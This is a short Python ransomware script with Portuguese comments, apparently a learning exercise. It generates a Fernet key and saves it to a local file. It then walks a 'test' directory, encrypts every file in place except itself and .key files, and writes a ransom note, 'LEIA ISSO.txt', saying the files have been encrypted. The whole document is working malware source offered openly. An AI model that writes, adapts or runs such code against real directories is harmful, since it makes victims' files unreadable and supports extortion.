import os
from cryptography.fernet import Fernet


# 1. gerar chave de criptografia e salvar.
def generate_key():
    generatedKey = Fernet.generate_key() 
    with open("generatedKey.key", "wb") as key_file:
        key_file.write(generatedKey)

# 2. carregar chave salva
def load_key():
    return open("generatedKey.key", "rb").read()

# 3. criptografar arquivo
def encrypt_file(files, generatedKey):
    f = Fernet(generatedKey)
    with open(files, "rb") as file:
        data = file.read()
        encryptedData = f.encrypt(data)
        with open(files, "wb") as file:
            file.write(encryptedData)

# 4. econtrar aruqivos para criptografar
def findFiles(dir):
    list = []
    for root, _, files in os.walk(dir):
        for name in files:
            path = os.path.join(root, name)
            if name != "ransomware.py" and not name.endswith(".key"):
                list.append(path)
    return list

# 5. mensagem de resgate
def createMessage():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!")

# 6. execução principal
def main():
    generate_key()
    key = load_key()
    files = findFiles("test")
    for file in files:
        encrypt_file(file, key)
        createMessage()
        print("done")

if __name__ == "__main__":
    main()